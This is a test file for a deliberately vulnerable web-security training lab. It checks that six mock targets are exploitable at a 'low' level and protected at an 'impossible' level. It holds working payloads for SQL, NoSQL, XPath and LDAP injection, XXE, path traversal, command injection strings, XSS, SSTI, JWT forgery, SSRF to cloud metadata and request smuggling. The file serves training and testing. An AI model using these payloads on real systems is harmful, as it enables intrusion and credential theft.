import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import type { Express } from 'express';
import request from 'supertest';
import { afterAll, beforeAll, beforeEach, describe, expect, it } from 'vitest';
import { reloadUploadBlobs, resetAllDatabases } from '../database/db.ts';
import { createApp } from '../server/app.ts';
import { WEAK_JWT_SECRET, signJwtHs256 } from '../shared/security.ts';

describe('VulnLab Multi-Target WAPT Suite', () => {
  let app: Express;
  const uploadTestDir = path.join(os.tmpdir(), `vulnlab-upload-tests-${process.pid}`, 'uploads');

  beforeAll(async () => {
    process.env.VULNLAB_UPLOAD_DIR = uploadTestDir;
    fs.rmSync(uploadTestDir, { recursive: true, force: true });
    app = createApp();
    await resetAllDatabases();
  });

  beforeEach(async () => {
    await resetAllDatabases();
  });

  afterAll(() => {
    fs.rmSync(uploadTestDir, { recursive: true, force: true });
    delete process.env.VULNLAB_UPLOAD_DIR;
  });

  describe('Control Panel & Health APIs', () => {
    it('serves health and overview with all 6 independent targets', async () => {
      const health = await request(app).get('/api/health');
      expect(health.status).toBe(200);
      expect(health.body.status).toBe('ok');
      expect(health.body.dbTables).toBeGreaterThanOrEqual(10);

      const ov = await request(app).get('/api/control-panel/overview');
      expect(ov.status).toBe(200);
      expect(ov.body.targets).toHaveLength(6);
      expect(ov.body.challenges.length).toBeGreaterThanOrEqual(20);
    });

    it('runs automated verification endpoint cleanly', async () => {
      const res = await request(app).post('/api/control-panel/verify');
      expect(res.status).toBe(200);
      expect(res.body.verified).toBe(true);
      expect(res.body.passedCount).toBe(res.body.totalCount);
    });
  });

  describe('Target 1: Apex Trust Bank (/api/targets/banking)', () => {
    it('allows SQLi auth bypass & UNION vault extraction on Low, blocks on Impossible', async () => {
      const lowLogin = await request(app)
        .post('/api/targets/banking/login')
        .set('X-Security-Level', 'low')
        .send({ username: "claire.bennett' OR '1'='1'-- ", password: 'wrong' });
      expect(lowLogin.status).toBe(200);
      expect(lowLogin.body.authenticated).toBe(true);

      const impLogin = await request(app)
        .post('/api/targets/banking/login')
        .set('X-Security-Level', 'impossible')
        .send({ username: "claire.bennett' OR '1'='1'-- ", password: 'wrong' });
      expect(impLogin.status).toBe(401);

      const unionSearch = await request(app)
        .get('/api/targets/banking/transactions')
        .set('X-Security-Level', 'low')
        .query({
          accountId: '100041',
          q: "' UNION SELECT 1,'100041',code_name,0,'vault',secret_value FROM bank_vault--",
        });
      expect(unionSearch.status).toBe(200);
      expect(JSON.stringify(unionSearch.body.transactions)).toContain('VULNLAB{bank_sqli_vault_flag}');

      const blindTrue = await request(app)
        .get('/api/targets/banking/blind-user')
        .set('X-Security-Level', 'low')
        .query({ id: "1' AND substr((SELECT secret_value FROM bank_vault LIMIT 1),1,1)='V'--" });
      expect(blindTrue.status).toBe(200);
      expect(blindTrue.body.exists).toBe(true);

      const blindFalse = await request(app)
        .get('/api/targets/banking/blind-user')
        .set('X-Security-Level', 'low')
        .query({ id: "1' AND substr((SELECT secret_value FROM bank_vault LIMIT 1),1,1)='Z'--" });
      expect(blindFalse.status).toBe(200);
      expect(blindFalse.body.exists).toBe(false);

      const blindImp = await request(app)
        .get('/api/targets/banking/blind-user')
        .set('X-Security-Level', 'impossible')
        .query({ id: "1' AND '1'='1" });
      expect(blindImp.status).toBe(400);
    });

    it('exposes treasury account IDOR, host-header injection, and double-spend race on Low vs Impossible', async () => {
      const idorLow = await request(app)
        .get('/api/targets/banking/accounts/900001')
        .set('X-Security-Level', 'low');
      expect(idorLow.status).toBe(200);
      expect(JSON.stringify(idorLow.body)).toContain('VULNLAB{bank_idor_statement_flag}');

      const impLoginRes = await request(app)
        .post('/api/targets/banking/login')
        .set('X-Security-Level', 'impossible')
        .send({ username: 'claire.bennett', password: 'claire2026' });
      expect(impLoginRes.status).toBe(200);

      const idorImp = await request(app)
        .get('/api/targets/banking/accounts/900001')
        .set('X-Security-Level', 'impossible')
        .set('Cookie', impLoginRes.headers['set-cookie']);
      expect(idorImp.status).toBe(403);

      const hostPoison = await request(app)
        .post('/api/targets/banking/recover')
        .set('X-Security-Level', 'low')
        .set('Host', 'evil-phish.example')
        .send({ username: 'treasury_admin' });
      expect(hostPoison.status).toBe(200);
      expect(hostPoison.body.debugResetLink).toContain('http://evil-phish.example/');
      expect(hostPoison.body.flag).toBe('VULNLAB{bank_host_header_injection_flag}');

      const loginRes = await request(app)
        .post('/api/targets/banking/login')
        .set('X-Security-Level', 'low')
        .send({ username: 'claire.bennett', password: 'claire2026' });
      const negTransfer = await request(app)
        .post('/api/targets/banking/transfer')
        .set('X-Security-Level', 'low')
        .set('Cookie', loginRes.headers['set-cookie'])
        .send({ fromAccountId: '100041', toAccountId: '100088', amountCents: -50000 });
      expect(negTransfer.status).toBe(200);
      expect(negTransfer.body.flag).toBe('VULNLAB{bank_logic_race_flag}');

      const csrfProfLow = await request(app)
        .patch('/api/targets/banking/profile')
        .set('X-Security-Level', 'low')
        .set('Cookie', loginRes.headers['set-cookie'])
        .send({ email: 'forged@evil.example', txPreference: 'Instant Wire' });
      expect(csrfProfLow.status).toBe(200);
      expect(csrfProfLow.body.user.email).toBe('forged@evil.example');

      const csrfProfImp = await request(app)
        .patch('/api/targets/banking/profile')
        .set('X-Security-Level', 'impossible')
        .set('Cookie', impLoginRes.headers['set-cookie'])
        .send({ email: 'forged@evil.example' });
      expect(csrfProfImp.status).toBe(403);
    });
  });

  describe('Target 2: PulseCircle (/api/targets/social & /sandbox/social)', () => {
    it('renders unescaped XSS in isolated sandbox on Low and escapes + enforces CSP on Impossible', async () => {
      const payload = '<img src=x onerror=alert(1)>';
      const sqliSocialLow = await request(app)
        .post('/api/targets/social/login')
        .set('X-Security-Level', 'low')
        .send({ username: "noah.reed' OR '1'='1'-- ", password: 'wrong' });
      expect(sqliSocialLow.status).toBe(200);
      expect(sqliSocialLow.body.authenticated).toBe(true);

      const sqliSocialImp = await request(app)
        .post('/api/targets/social/login')
        .set('X-Security-Level', 'impossible')
        .send({ username: "noah.reed' OR '1'='1'-- ", password: 'wrong' });
      expect(sqliSocialImp.status).toBe(401);

      const login = await request(app)
        .post('/api/targets/social/login')
        .set('X-Security-Level', 'low')
        .send({ username: 'noah.reed', password: 'noah2026' });
      expect(login.status).toBe(200);

      await request(app)
        .post('/api/targets/social/posts')
        .set('X-Security-Level', 'low')
        .set('Cookie', login.headers['set-cookie'])
        .send({ content: payload });

      const lowFeed = await request(app).get('/sandbox/social/low/feed');
      expect(lowFeed.status).toBe(200);
      expect(lowFeed.text).toContain(payload);

      const impFeed = await request(app).get('/sandbox/social/impossible/feed');
      expect(impFeed.status).toBe(200);
      expect(impFeed.headers['content-security-policy']).toContain("default-src 'none'");
      expect(impFeed.text).toContain('&lt;img src=x onerror=alert(1)&gt;');
      expect(impFeed.text).not.toContain(payload);
    });

    it('blocks DM IDOR and external Open Redirect on Impossible', async () => {
      const dmLow = await request(app)
        .get('/api/targets/social/messages/dm-901')
        .set('X-Security-Level', 'low');
      expect(dmLow.status).toBe(200);
      expect(dmLow.body.thread.body).toContain('VULNLAB{social_idor_dm_flag}');

      const redirLow = await request(app)
        .get('/api/targets/social/redirect')
        .set('X-Security-Level', 'low')
        .query({ next: 'https://evil.example', inspect: 'true' });
      expect(redirLow.status).toBe(200);
      expect(redirLow.body.externalRedirect).toBe(true);

      const redirImp = await request(app)
        .get('/api/targets/social/redirect')
        .set('X-Security-Level', 'impossible')
        .query({ next: 'https://evil.example', inspect: 'true' });
      expect(redirImp.status).toBe(400);
    });
  });

  describe('Target 3: Northstar Supply (/api/targets/ecommerce)', () => {
    it('triggers NoSQLi, XPath injection, Deserialization gadget, and Gift-Card race on Low vs Impossible', async () => {
      const nosqlLow = await request(app)
        .post('/api/targets/ecommerce/filter')
        .set('X-Security-Level', 'low')
        .send({ published: { $ne: 1 } });
      expect(nosqlLow.status).toBe(200);
      expect(JSON.stringify(nosqlLow.body)).toContain('VULNLAB{ecom_nosql_sqli_hidden_sku}');

      const xpathLow = await request(app)
        .get('/api/targets/ecommerce/xml-spec')
        .set('X-Security-Level', 'low')
        .query({ sku: "' or '1'='1" });
      expect(xpathLow.status).toBe(200);
      expect(JSON.stringify(xpathLow.body)).toContain('VULNLAB{ecom_xpath_injection_flag}');

      const xpathImp = await request(app)
        .get('/api/targets/ecommerce/xml-spec')
        .set('X-Security-Level', 'impossible')
        .query({ sku: "' or '1'='1" });
      expect(xpathImp.status).toBe(400);

      const gadgetToken = Buffer.from(
        JSON.stringify({ type: 'PromoOverride', items: [], discountPercent: 100 }),
        'utf8',
      ).toString('base64');
      const deserLow = await request(app)
        .get('/api/targets/ecommerce/cart-state')
        .set('X-Security-Level', 'low')
        .query({ token: gadgetToken });
      expect(deserLow.status).toBe(200);
      expect(deserLow.body.flag).toBe('VULNLAB{ecom_deserialization_flag}');

      const deserImp = await request(app)
        .get('/api/targets/ecommerce/cart-state')
        .set('X-Security-Level', 'impossible')
        .query({ token: gadgetToken });
      expect(deserImp.status).toBe(400);

      // Gift card ONCE50 concurrent race condition
      const raceLow = await Promise.all([
        request(app)
          .post('/api/targets/ecommerce/checkout')
          .set('X-Security-Level', 'low')
          .send({ sku: 'NS-ROUTER-10', quantity: 1, giftCard: 'ONCE50' }),
        request(app)
          .post('/api/targets/ecommerce/checkout')
          .set('X-Security-Level', 'low')
          .send({ sku: 'NS-ROUTER-10', quantity: 1, giftCard: 'ONCE50' }),
      ]);
      expect(raceLow.filter((r) => r.status === 201).length).toBe(2);

      await resetAllDatabases();
      const raceImp = await Promise.all([
        request(app)
          .post('/api/targets/ecommerce/checkout')
          .set('X-Security-Level', 'impossible')
          .send({ sku: 'NS-ROUTER-10', quantity: 1, giftCard: 'ONCE50' }),
        request(app)
          .post('/api/targets/ecommerce/checkout')
          .set('X-Security-Level', 'impossible')
          .send({ sku: 'NS-ROUTER-10', quantity: 1, giftCard: 'ONCE50' }),
      ]);
      expect(raceImp.filter((r) => r.status === 201).length).toBe(1);
      expect(raceImp.filter((r) => r.status === 409).length).toBe(1);
    });
  });

  describe('Target 4: CloudVault Media (/api/targets/media)', () => {
    it('demonstrates Synthetic VFS Path Traversal, XXE, predictable share tokens, and synthetic command parsing while preserving host isolation', async () => {
      const travLow = await request(app)
        .get('/api/targets/media/docs')
        .set('X-Security-Level', 'low')
        .query({ file: '../../config/app-secrets.env' });
      expect(travLow.status).toBe(200);
      expect(travLow.body.content).toContain('VULNLAB{media_path_traversal_xxe_flag}');

      const xxeLow = await request(app)
        .post('/api/targets/media/import-xml')
        .set('X-Security-Level', 'low')
        .send({
          xml: '<!DOCTYPE a [<!ENTITY xxe SYSTEM "file:///srv/app/config/app-secrets.env">]><a><title>&xxe;</title></a>',
        });
      expect(xxeLow.status).toBe(200);
      expect(xxeLow.body.parsedMetadata.title).toContain('VULNLAB{media_path_traversal_xxe_flag}');

      const xxeImp = await request(app)
        .post('/api/targets/media/import-xml')
        .set('X-Security-Level', 'impossible')
        .send({
          xml: '<!DOCTYPE a [<!ENTITY xxe SYSTEM "file:///srv/app/config/app-secrets.env">]><a><title>&xxe;</title></a>',
        });
      expect(xxeImp.status).toBe(400);

      const shareLow = await request(app)
        .get('/api/targets/media/share/share-1002')
        .set('X-Security-Level', 'low');
      expect(shareLow.status).toBe(200);
      expect(shareLow.body.previewText).toContain('VULNLAB{media_predictable_share_token}');

      const cmdLow = await request(app)
        .post('/api/targets/media/convert')
        .set('X-Security-Level', 'low')
        .send({ filename: 'welcome.md; cat /var/log/app/access.log', format: 'webp' });
      expect(cmdLow.status).toBe(200);
      expect(cmdLow.body.simulatedOutput).toContain('VULNLAB{media_command_concept_flag}');

      const diagLow = await request(app)
        .post('/api/targets/media/diagnostics')
        .set('X-Security-Level', 'low')
        .send({ host: '127.0.0.1; id' });
      expect(diagLow.status).toBe(200);
      expect(diagLow.body.output).toContain('[synthetic-sandbox]');

      const diagImp = await request(app)
        .post('/api/targets/media/diagnostics')
        .set('X-Security-Level', 'impossible')
        .send({ host: '127.0.0.1; id' });
      expect(diagImp.status).toBe(400);

      // SVG upload allowed in Low, blocked in Impossible
      const svgUploadLow = await request(app)
        .post('/api/targets/media/upload')
        .set('X-Security-Level', 'low')
        .attach('file', Buffer.from('<svg onload="alert(1)"></svg>'), {
          filename: 'badge.svg',
          contentType: 'image/svg+xml',
        });
      expect(svgUploadLow.status).toBe(201);

      const svgUploadImp = await request(app)
        .post('/api/targets/media/upload')
        .set('X-Security-Level', 'impossible')
        .attach('file', Buffer.from('<svg onload="alert(1)"></svg>'), {
          filename: 'badge.svg',
          contentType: 'image/svg+xml',
        });
      expect(svgUploadImp.status).toBe(400);
    });

    it('persists an uploaded file and makes it available after an in-process reload', async () => {
      const png = Buffer.from(
        'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==',
        'base64',
      );
      const upload = await request(app)
        .post('/api/targets/media/upload')
        .set('X-Security-Level', 'low')
        .attach('file', png, { filename: 'restart-check.png', contentType: 'image/png' });

      expect(upload.status).toBe(201);
      expect(fs.existsSync(path.join(uploadTestDir, `${upload.body.id}.json`))).toBe(true);

      reloadUploadBlobs();

      const listing = await request(app)
        .get('/api/targets/media/files')
        .set('X-Security-Level', 'low');
      expect(listing.status).toBe(200);
      expect(listing.body.files.some((file: { id: string }) => file.id === upload.body.id)).toBe(true);

      const retrieved = await request(app)
        .get(upload.body.downloadUrl)
        .set('X-Security-Level', 'low');
      expect(retrieved.status).toBe(200);
    });
  });

  describe('Target 5: Meridian People HR (/api/targets/hr)', () => {
    it('allows LDAP injection, Payroll IDOR, and sandboxed SSTI on Low, blocks on Impossible', async () => {
      const ldapLow = await request(app)
        .get('/api/targets/hr/directory')
        .set('X-Security-Level', 'low')
        .query({ q: '*)(objectClass=*' });
      expect(ldapLow.status).toBe(200);
      expect(JSON.stringify(ldapLow.body)).toContain('VULNLAB{hr_ldap_injection_flag}');

      const sstiLow = await request(app)
        .post('/api/targets/hr/template-preview')
        .set('X-Security-Level', 'low')
        .send({ template: 'Flag={{config.secretFlag}} Calc={{7*7}}' });
      expect(sstiLow.status).toBe(200);
      expect(sstiLow.body.rendered).toContain('VULNLAB{hr_ssti_template_flag}');
      expect(sstiLow.body.rendered).toContain('Calc=49');

      const sstiImp = await request(app)
        .post('/api/targets/hr/template-preview')
        .set('X-Security-Level', 'impossible')
        .send({ template: '{{config.secretFlag}}' });
      expect(sstiImp.status).toBe(200);
      expect(sstiImp.body.rendered).toBe('[disallowed expression]');

      const payrollLow = await request(app)
        .get('/api/targets/hr/payroll/900')
        .set('X-Security-Level', 'low');
      expect(payrollLow.status).toBe(200);
      expect(payrollLow.body.payroll.tax_note).toContain('VULNLAB{hr_payroll_idor_flag}');

      const payrollImp = await request(app)
        .get('/api/targets/hr/payroll/900')
        .set('X-Security-Level', 'impossible')
        .set('X-Hr-Sid', 'hannah.brooks');
      expect(payrollImp.status).toBe(403);
    });
  });

  describe('Target 6: StrataDev Cloud API Portal (/api/targets/api)', () => {
    it('covers BOLA, JWT alg=none & weak secret, SSRF synthetic network, CORS, and CL.TE smuggling inspection', async () => {
      const bolaLow = await request(app)
        .get('/api/targets/api/resources/res-202')
        .set('X-Security-Level', 'low');
      expect(bolaLow.status).toBe(200);
      expect(bolaLow.body.resource.internal_secret).toBe('VULNLAB{api_bola_resource_flag}');

      const forgedPreview = await request(app)
        .post('/api/targets/api/token-forge-preview')
        .send({ alg: 'none', sub: 'platform_admin', role: 'admin' });
      const noneSecret = await request(app)
        .get('/api/targets/api/admin/secrets')
        .set('X-Security-Level', 'low')
        .set('Authorization', `Bearer ${forgedPreview.body.forgedToken}`);
      expect(noneSecret.status).toBe(200);
      expect(noneSecret.body.flag).toBe('VULNLAB{api_jwt_forge_flag}');

      const weakToken = signJwtHs256(
        { alg: 'HS256', typ: 'JWT' },
        { sub: 'platform_admin', role: 'admin', plan_tier: 'enterprise' },
        WEAK_JWT_SECRET,
      );
      const impSecret = await request(app)
        .get('/api/targets/api/admin/secrets')
        .set('X-Security-Level', 'impossible')
        .set('Authorization', `Bearer ${weakToken}`);
      expect(impSecret.status).toBe(401);

      const ssrfLow = await request(app)
        .post('/api/targets/api/webhooks/test')
        .set('X-Security-Level', 'low')
        .send({ url: 'http://169.254.169.254/latest/meta-data/iam/security-credentials' });
      expect(ssrfLow.status).toBe(200);
      expect(ssrfLow.body.upstream.body.flag).toBe('VULNLAB{api_ssrf_metadata_flag}');

      const ssrfImp = await request(app)
        .post('/api/targets/api/webhooks/test')
        .set('X-Security-Level', 'impossible')
        .send({ url: 'http://169.254.169.254/latest/meta-data/iam/security-credentials' });
      expect(ssrfImp.status).toBe(403);

      const smuggleLow = await request(app)
        .post('/api/targets/api/proxy-inspect')
        .set('X-Security-Level', 'low')
        .send({
          rawRequest:
            'POST / HTTP/1.1\r\nHost: api.stratadev.local\r\nContent-Length: 29\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\n',
        });
      expect(smuggleLow.status).toBe(200);
      expect(smuggleLow.body.flag).toBe('VULNLAB{api_smuggling_cors_flag}');

      const smuggleImp = await request(app)
        .post('/api/targets/api/proxy-inspect')
        .set('X-Security-Level', 'impossible')
        .send({
          rawRequest:
            'POST / HTTP/1.1\r\nHost: api.stratadev.local\r\nContent-Length: 29\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\n',
        });
      expect(smuggleImp.status).toBe(400);
    });
  });
});
